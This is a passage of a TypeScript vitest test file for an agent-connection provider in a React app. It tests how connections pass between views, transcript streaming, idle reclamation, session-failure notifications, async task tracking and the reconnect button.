    useEffect(
      () => bindTranscriptView(contextKey, session),
      [bindTranscriptView, contextKey, session]
    )
    return null
  }

  function tree(keys: string[], drawerSession = 42) {
    return (
      <AcpConnectionsProvider>
        <TaskProvider>
          <Probe />
          {keys.map((key) => (
            <View
              key={key}
              contextKey={key}
              session={key === DRAWER ? drawerSession : 42}
            />
          ))}
        </TaskProvider>
      </AcpConnectionsProvider>
    )
  }

  async function settle() {
    await act(async () => {
      await vi.advanceTimersByTimeAsync(0)
    })
  }

  /** The tab, then the drawer over it, both connected and idle. */
  async function openBoth(drawerSession?: number) {
    h.acpFollowConversation.mockResolvedValue(null)
    const view = render(tree([TAB]))
    await settle()
    const owner = latestAttachHandlers()
    emitAcpEvent(owner, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 1,
    })
    view.rerender(tree([TAB, DRAWER], drawerSession))
    await settle()
    const viewer = latestAttachHandlers()
    emitAcpEvent(viewer, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(h.store!.getConnection(DRAWER)?.isViewer).toBe(true)
    return { view, owner, viewer }
  }

  beforeEach(() => {
    vi.useFakeTimers()
    resetConversationRuntimeStore()
  })
  afterEach(() => {
    cleanup()
    vi.useRealTimers()
    resetConversationRuntimeStore()
  })

  it("hands the connection to the view still open when its owner closes", async () => {
    const { view } = await openBoth()

    view.rerender(tree([DRAWER]))
    await settle()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.attach.mock.results[0]!.value.detach).toHaveBeenCalled()
    expect(h.store!.getConnection(DRAWER)).toMatchObject({
      connectionId: "spawned-conn",
      status: "connected",
      isViewer: false,
    })

    // It owns the agent now, so the last view to close is the one that ends it.
    view.rerender(tree([]))
    await settle()
    expect(h.acpDisconnect).toHaveBeenCalledTimes(1)
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
  })

  it("hands over a busy owner's connection once its work settles", async () => {
    const { view, owner, viewer } = await openBoth()
    const both = (envelope: EventEnvelope) => {
      emitAcpEvent(owner, envelope)
      emitAcpEvent(viewer, envelope)
    }
    both({
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    view.rerender(tree([DRAWER]))
    both({
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(
        CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
      )
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.store!.getConnection(DRAWER)?.isViewer).toBe(false)
  })

  /** The reply as `conversationId`'s session shows it, one entry per item. */
  const replyIn = (conversationId: number) =>
    useConversationRuntimeStore
      .getState()
      .byConversationId.get(conversationId)
      ?.transcript?.items.map((item) =>
        "text" in item ? item.text : item.type
      )

  /** The transcript's stream: one envelope for the window, not one per view. */
  async function feed(...envelopes: Array<Record<string, unknown>>) {
    act(() => {
      for (const envelope of envelopes) {
        agentFeed.listener?.({ connection_id: "spawned-conn", ...envelope })
      }
    })
    await act(async () => {
      await vi.advanceTimersByTimeAsync(STREAM_FLUSH_MAX_MS)
    })
  }
  const opens = (seq: number, id: string, text: string) => ({
    seq,
    type: "item.upsert",
    item: { id, status: "in_progress", type: "assistant_text", text },
  })
  const appends = (seq: number, id: string, from: number, text: string) => ({
    seq,
    type: "item.append_text",
    item_id: id,
    channel: "text",
    from,
    text,
  })

  it("keeps the running reply, once, when the view that owns it closes", async () => {
    agentFeed.snapshot = async () => ({ seq: 0, session: {} })
    const { view, owner, viewer } = await openBoth()
    for (const handlers of [owner, viewer]) {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
    }
    await feed(opens(1, "m1", "Hello"), appends(2, "m1", 5, " world"))
    expect(replyIn(42)).toEqual(["Hello world"])

    // The turn waits on the user, so nothing more arrives for now: what the
    // remaining view shows is what was there.
    view.rerender(tree([DRAWER]))
    await settle()
    expect(replyIn(42)).toEqual(["Hello world"])
    await feed(appends(3, "m1", 11, ", again"))
    expect(replyIn(42)).toEqual(["Hello world, again"])
  })

  it("keeps showing the transcript after the hand-over", async () => {
    agentFeed.snapshot = async () => ({ seq: 0, session: {} })
    const { view } = await openBoth()
    await feed(opens(1, "m1", "Hello"))
    view.rerender(tree([DRAWER]))
    await settle()
    expect(h.store!.getConnection(DRAWER)?.isViewer).toBe(false)
    await feed(opens(2, "m2", "More"))
    expect(replyIn(42)).toEqual(["Hello", "More"])
  })

  it("keeps streaming into each view's own runtime session", async () => {
    // A conversation started in the drawer keeps its draft session there.
    const DRAFT = -7
    agentFeed.snapshot = async () => ({ seq: 0, session: {} })
    await openBoth(DRAFT)
    await feed(opens(1, "m1", "Hello"), appends(2, "m1", 5, " world"))
    for (const id of [42, DRAFT]) {
      expect(replyIn(id)).toEqual(["Hello world"])
    }
  })
})

// A view claims the active key while it is the one on screen, and has to give
// the claim back once it is gone for good. A stale active key is touched by the
// keepalive and skipped by the idle sweep, so the busy owner a closed view left
// running would never be reclaimed, even after its work settled.
describe("AcpConnectionsProvider active key across a view's lifetime", () => {
  function Pane({
    contextKey,
    workingDir,
  }: {
    contextKey: string
    workingDir?: string
  }) {
    const { handleFocus } = useConnectionLifecycle({
      contextKey,
      agentType: "claude_code",
      isActive: true,
      workingDir,
      sessionId: "sess-1",
      conversationId: 42,
    })
    return <input aria-label={contextKey} onFocus={handleFocus} />
  }

  function tree(
    panes: { contextKey: string; workingDir?: string; mount?: string }[]
  ) {
    return (
      <AcpConnectionsProvider>
        <TaskProvider>
          <Probe />
          {panes.map(({ mount, ...pane }) => (
            <Pane key={mount ?? pane.contextKey} {...pane} />
          ))}
        </TaskProvider>
      </AcpConnectionsProvider>
    )
  }

  it.each([
    [TAB, "drawer-42"],
    ["drawer-42", TAB],
  ])(
    "keeps %s streaming when %s mounts and takes focus",
    async (first, second) => {
      const owner = { contextKey: first, workingDir: "/tmp/x" }
      h.acpFollowConversation.mockResolvedValue(null)
      const view = render(tree([owner]))
      await act(async () => {})
      const handlers = startSessionTurn()
      const original = h.store!.getConnection(first)
      expect(original?.status).toBe("prompting")

      h.acpFollowConversation.mockResolvedValue({
        connection_id: "spawned-conn",
        event_seq: 2,
      })
      view.rerender(tree([owner, { contextKey: second, workingDir: "/tmp/x" }]))
      await act(async () => {})
      expect(h.store!.getActiveKey()).toBe(second)
      expect(h.store!.getConnection(first)).toBe(original)
      expect(h.store!.getConnection(second)?.isViewer).toBe(true)
      expect(h.attach).toHaveBeenLastCalledWith(
        "spawned-conn",
        { sinceSeq: undefined },
        expect.anything()
      )

      await act(async () => {
        view.getByLabelText(second).focus()
        view.getByLabelText(first).focus()
        await h.actions!.connect(second, "claude_code", "/tmp/x", "sess-1", 42)
        await h.actions!.connect(first, "claude_code", "/tmp/x", "sess-1", 42)
      })
      expect(h.acpFollowConversation).toHaveBeenCalledTimes(2)
      expect(h.attach).toHaveBeenCalledTimes(2)
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      view.rerender(tree([owner]))
      expect(h.store!.getConnection(second)).toBeUndefined()
      expect(h.attach.mock.results[0]!.value.detach).not.toHaveBeenCalled()
      expect(h.acpDisconnect).not.toHaveBeenCalled()
      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason: "end_turn",
      })
      expect(h.store!.getConnection(first)?.status).toBe("connected")
    }
  )

  it("reclaims the busy owner a closed view left running once its work settles", async () => {
    vi.useFakeTimers()
    try {
      h.acpFollowConversation.mockResolvedValue(null)
      const view = render(tree([{ contextKey: TAB, workingDir: "/tmp/x" }]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0)
      })
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "connected",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "async_task",
        delta: {
          task_id: "call_bg_1",
          spawned: true,
          name: "npm run dev",
          task_type: "shell",
          can_stop: true,
        },
      })
      expect(h.store!.getActiveKey()).toBe(TAB)

      // The tab closes while the terminal runs: the agent is kept, not killed.
      view.rerender(tree([]))
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "async_task",
        delta: { task_id: "call_bg_1", spawned: false, state: "completed" },
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("keeps a closed view's connection until its agents are through", async () => {
    vi.useFakeTimers()
    try {
      h.acpFollowConversation.mockResolvedValue(null)
      const view = render(tree([{ contextKey: TAB, workingDir: "/tmp/x" }]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0)
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "connected",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "agents_at_work",
        agents: [{ conversation_id: 9, title: "tests" }],
      })

      view.rerender(tree([]))
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).not.toHaveBeenCalled()

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "agents_at_work",
        agents: [],
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(
          CONNECTION_IDLE_TIMEOUT_MS + IDLE_SWEEP_INTERVAL_MS + 1000
        )
      })
      expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
    } finally {
      vi.useRealTimers()
    }
  })

  it("leaves a successor's claim alone when an earlier view goes away", async () => {
    const SECOND = "conv-1-claude_code-43"
    const view = render(tree([{ contextKey: TAB }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)

    view.rerender(tree([{ contextKey: TAB }, { contextKey: SECOND }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(SECOND)

    view.rerender(tree([{ contextKey: SECOND }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(SECOND)

    view.rerender(tree([]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBeNull()
  })

  // The desktop/mobile layout swap remounts every view in one commit without
  // moving any, so it is not a transient unmount: the departing view releases,
  // and the arriving view for the same key claims it again after that.
  it("ends with the key claimed when a view is remounted in one commit", async () => {
    const view = render(tree([{ contextKey: TAB, mount: "desktop" }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)

    view.rerender(tree([{ contextKey: TAB, mount: "mobile" }]))
    await act(async () => {})
    expect(h.store!.getActiveKey()).toBe(TAB)
  })
})

// AIR typed session failures: retry warnings must settle ONLY at a clean
// `end_turn` — a cancelled/failed exit did not recover, and a failed turn's
// terminal failure arrives as a `session_failure` event emitted just before
// its `turn_complete` (the record rides the prompt RESPONSE `_meta`; both
// adapters disguise that response as `end_turn`). Settling on any
// leave-prompting transition painted a still-dead connection as a recovered
// warning (2026-08-15 field report).
describe("AcpConnectionsProvider AIR session-failure lifecycle", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function failure(
    id: string,
    revision: number,
    severity: string,
    title: string
  ) {
    return {
      id,
      revision,
      category: "connection",
      severity,
      title,
      actions: ["new_session"],
    }
  }

  it("escalates the response-borne terminal error instead of settling it at the disguised end_turn", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        5,
        "warning",
        "Reconnecting to Claude, attempt 5 of 5."
      ),
    })
    // The terminal record rides the prompt response; the backend emits it
    // BEFORE turn_complete as a same-id higher-revision error escalation.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        6,
        "error",
        "The connection to Claude was lost."
      ),
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })

    const failures = h.store!.getConnection(TAB)?.sessionFailures
    expect(failures).toHaveLength(1)
    expect(failures?.[0]).toMatchObject({
      id: "t1:error",
      revision: 6,
      severity: "error",
      resolved: false,
    })
  })

  it("tells the OS the disguised end_turn failed, instead of 'finished responding'", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        1,
        "error",
        "The connection to Claude was lost."
      ),
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      failure: "The connection to Claude was lost.",
    })

    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.tCalls).toContainEqual([
      "notificationError",
      { agent: "Claude Code", message: "The connection to Claude was lost." },
    ])
  })

  // codex-acp 2.14 rejects the prompt (-32003) with the record in the
  // error's data: the backend sends the record, no `error`, then `rejected`.
  it("tells the OS a rejected turn its record reported failed", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: {
        ...failure(
          "t1:error",
          1,
          "error",
          "Your API project has reached its spend limit."
        ),
        category: "limit",
        actions: [],
      },
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "rejected",
      failure: "Your API project has reached its spend limit.",
    })

    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.tCalls).toContainEqual([
      "notificationError",
      {
        agent: "Claude Code",
        message: "Your API project has reached its spend limit.",
      },
    ])
  })

  // The record of the failed turn stays until the next prompt.
  it("tells the OS a turn of the agent's own finished after a failed one", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure("t1:error", 1, "error", "You've hit your limit"),
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      origin: "agent_initiated",
    })

    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith(
      "turn_complete",
      expect.anything()
    )
  })

  // A rejection without a record told the OS through its own `error`.
  it("adds nothing at a rejected turn with no record", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    h.notifyDesktop.mockClear()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "rejected",
    })

    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("notifies 'finished' for a clean turn only — never for a cancelled one", async () => {
    const handlers = await connectOwner()
    const turn = (seq: number, stop_reason: string) => {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: seq + 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason,
      })
    }
    h.notifyDesktop.mockClear()
    turn(1, "cancelled")
    expect(h.notifyDesktop).not.toHaveBeenCalled()
    turn(3, "end_turn")
    expect(h.notifyDesktop).toHaveBeenCalledTimes(1)
    expect(h.notifyDesktop).toHaveBeenCalledWith(
      "turn_complete",
      expect.anything()
    )
  })

  it("keeps warnings active across a cancelled exit and settles them only on a clean end_turn", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failure(
        "t1:error",
        1,
        "warning",
        "Reconnecting to Claude, attempt 1 of 5."
      ),
    })
    // Cancelled exit: not recovery — the amber strip must survive it.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "cancelled",
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures?.[0]).toMatchObject({
      id: "t1:error",
      resolved: false,
    })

    // A later clean turn end is the recovery evidence that settles it.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    expect(h.store!.getConnection(TAB)?.sessionFailures?.[0]).toMatchObject({
      id: "t1:error",
      resolved: true,
    })
  })
})

describe("AcpConnectionsProvider AIR async tasks", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("merges partial deltas into one row and refuses to create from a progress tick", async () => {
    const handlers = await connectOwner()
    // Progress for an unannounced task: its identity frame was missed, so a
    // placeholder row would be worse than none.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "ghost", spawned: false, state: "running" },
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(0)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "t1",
        spawned: true,
        name: "pnpm test",
        task_type: "shell",
        description: "pnpm test --watch",
        show_in_transcript: true,
        can_stop: true,
      },
    })
    // Absent fields must leave the announced identity alone.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "t1",
        spawned: false,
        last_tool_name: "Bash",
        output_file_path: "/tmp/tasks/t1.output",
      },
    })

    const tasks = h.store!.getConnection(TAB)?.asyncTasks ?? []
    expect(tasks).toHaveLength(1)
    expect(tasks[0]).toMatchObject({
      task_id: "t1",
      name: "pnpm test",
      task_type: "shell",
      state: "running",
      last_tool_name: "Bash",
      output_file_path: "/tmp/tasks/t1.output",
    })

    // Settled rows are RETAINED — the adapter revises a finished task (a late
    // output path, or correcting a best-effort `stopped` into the real
    // outcome), and an evicted row would come back nameless.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "t1", spawned: false, state: "completed" },
    })
    const settled = h.store!.getConnection(TAB)?.asyncTasks ?? []
    expect(settled).toHaveLength(1)
    expect(settled[0]).toMatchObject({ state: "completed", name: "pnpm test" })
  })

  // A fork attaches to a NEW session id. The old session's tasks can never
  // settle again — the adapter publishes their terminal frames on the id the
  // connection has left — so the backend drops its table and this reducer has
  // to follow. It can't wait for a snapshot to do it: an empty snapshot table
  // reads as "nothing to say", not "clear yours".
  it("drops task rows when the session id changes, but not on a replay", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "s1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "t1", spawned: true, name: "watch", can_stop: true },
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(1)

    // Re-announcing the SAME id is a replay, not a fork.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "s1",
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(1)

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "s2",
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(0)
  })
})

// The composer's connection-status popover. Unlike `reapplyConfig` (live owners
// only), this has to work from EVERY state the icon can show — including the
// states where the store holds no entry at all.
describe("AcpConnectionsProvider reconnect (status-icon button)", () => {
  async function connectOwner() {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
  }

  it("restarts a live owner with the same identity", async () => {
    await connectOwner()
    h.acpConnect.mockResolvedValue(opened("respawned-conn"))

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(true)
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn")
    // Same agent / cwd / session — the point is a fresh PROCESS, not new params,
    // which is exactly what connect()'s "nothing changed" fast path would skip.
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42,
      undefined,
      expect.anything()
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("respawned-conn")
  })

  it("rebuilds even when the backend no longer knows the connection", async () => {
    await connectOwner()
    // The single most important case for this button: the agent process is
    // already gone (reaped by another window, crashed, backend restarted), so
    // the teardown 404s. That must not abort the respawn.
    h.acpDisconnect.mockRejectedValue(new Error("Connection not found"))
    h.acpConnect.mockResolvedValue(opened("respawned-conn"))

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(true)
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42,
      undefined,
      expect.anything()
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("respawned-conn")
  })

  it("reconnects a tab whose connection is gone entirely", async () => {
    await connectOwner()
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    h.acpConnect.mockClear()
    h.acpDisconnect.mockClear()

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(true)
    // Nothing to tear down — the params come from what connect() recorded.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42,
      undefined,
      expect.anything()
    )
  })

  it("reconnects after a connect that never produced a connection", async () => {
    // The `error` state the icon shows for an agent that failed its preflight:
    // no store entry was ever created, so only the recorded params survive.
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: false,
      installed_version: null,
      host_tools_agent_mode: false,
    })
    await mountProvider()
    await act(async () => {
      await h
        .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        .catch(() => {})
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.actions!.getReconnectInfo(TAB)).toEqual({
      agentType: "claude_code",
      workingDir: "/tmp/x",
      sessionId: "sess-1",
    })

    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
    })
    h.acpFollowConversation.mockResolvedValue(null)
    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42,
      undefined,
      expect.anything()
    )
  })

  it("re-attaches a viewer without killing the owner's agent", async () => {
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)

    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
  })

  it("is a no-op for a key that was never connected", async () => {
    await mountProvider()

    expect(h.actions!.getReconnectInfo(TAB)).toBeNull()
    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(false)
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("refuses a connection that is only shown here", async () => {
    await mountProvider()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "child-conn",
        parentConnectionId: "parent-conn",
        agentType: "claude_code",
      })
    })
    expect(h.store!.getConnection("child-conn")?.isDelegationChild).toBe(true)

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect("child-conn")
    })

    expect(result).toBe(false)
    expect(h.actions!.getReconnectInfo("child-conn")).toBeNull()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("forgets remembered params on disconnectAll, so a recycled key can't resurrect the old session", async () => {
    await connectOwner()
    await act(async () => {
      await h.actions!.disconnectAll()
    })

    expect(h.actions!.getReconnectInfo(TAB)).toBeNull()
  })

  it("still rebuilds when a connect for the same key is already in flight", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()

    let releaseConnect: (connectionId: string) => void = () => {}
    h.acpConnect.mockImplementationOnce(
      () =>
        new Promise<ReturnType<typeof opened>>((res) => {
          releaseConnect = (id) => res(opened(id))
        })
    )

    let firstConnect: Promise<void> | undefined
    await act(async () => {
      firstConnect = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
      await Promise.resolve()
    })

    // The state users actually click this button in: the connect is HUNG, so
    // there is no store entry to tear down and the params are identical.
    // connect() parks a same-parameter request as pending and its `finally`
    // then drops it as a duplicate — so this used to spin the button once and
    // change nothing at all.
    h.acpConnect.mockResolvedValue(opened("respawned-conn"))
    let reconnectResult: Promise<boolean> | undefined
    await act(async () => {
      reconnectResult = h.actions!.reconnect(TAB)
      await Promise.resolve()
    })

    await act(async () => {
      releaseConnect("spawned-conn")
      await firstConnect
      await reconnectResult
    })

    expect(await reconnectResult).toBe(true)
    // Waited for the hung attempt to settle, then rebuilt what it produced.
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn")
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42,
      undefined,
      expect.anything()
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("respawned-conn")
  })

  it("gives the button back when the in-flight connect never answers", async () => {
    vi.useFakeTimers()
    try {
      h.acpFollowConversation.mockResolvedValue(null)
      await mountProvider()
      // Never resolves: a wedged IPC, which is a state users click Reconnect
      // from. Waiting on it unbounded would spin the button forever.
      h.acpConnect.mockImplementationOnce(() => new Promise<never>(() => {}))
      await act(async () => {
        void h
          .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
          .catch(() => {})
        await Promise.resolve()
      })

      let settled: boolean | undefined
      const pending = h.actions!.reconnect(TAB).then((r) => {
        settled = r
        return r
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(15_000)
      })
      await act(async () => {
        await pending
      })

      // Reports "nothing happened" rather than hanging — the user can retry.
      expect(settled).toBe(false)
    } finally {
      vi.useRealTimers()
    }
  })

  it("resumes the session the BACKEND minted once the entry is gone", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    // A new conversation connects with no sessionId at all — the backend mints
    // one later, and it only ever lands on the store entry.
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", undefined, 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "minted-1",
    })
    expect(h.store!.getConnection(TAB)?.sessionId).toBe("minted-1")

    // Whatever removes the entry (backend GC via connection_gone, the idle
    // sweep, the unmount cleanup) leaves only the recorded params behind.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.actions!.getReconnectInfo(TAB)?.sessionId).toBe("minted-1")

    h.acpConnect.mockClear()
    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    // Reconnecting on the request AS ISSUED would pass sessionId undefined —
    // a brand-new ACP session, silently abandoning the conversation's history.
    expect(h.acpConnect).toHaveBeenCalledWith(
